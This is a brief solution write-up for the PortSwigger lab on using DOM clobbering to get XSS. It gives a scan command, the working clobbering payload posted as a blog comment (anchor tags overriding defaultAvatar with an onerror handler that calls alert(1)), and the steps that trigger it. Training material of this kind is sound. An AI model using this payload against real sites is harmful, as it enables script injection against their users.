# Exploiting DOM clobbering to enable XSS

https://portswigger.net/web-security/dom-based/dom-clobbering/lab-dom-xss-exploiting-dom-clobbering

## Exploit

1. `python -m lib.dom.scan <lab-url>/post?postId=1` — identify the source and sink.
2. Post a blog comment containing:
   ```
   <a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">
   ```
3. Post a second comment (any text), then reload the post → the clobbered `defaultAvatar.avatar` fires `alert(1)`; the lab is solved.
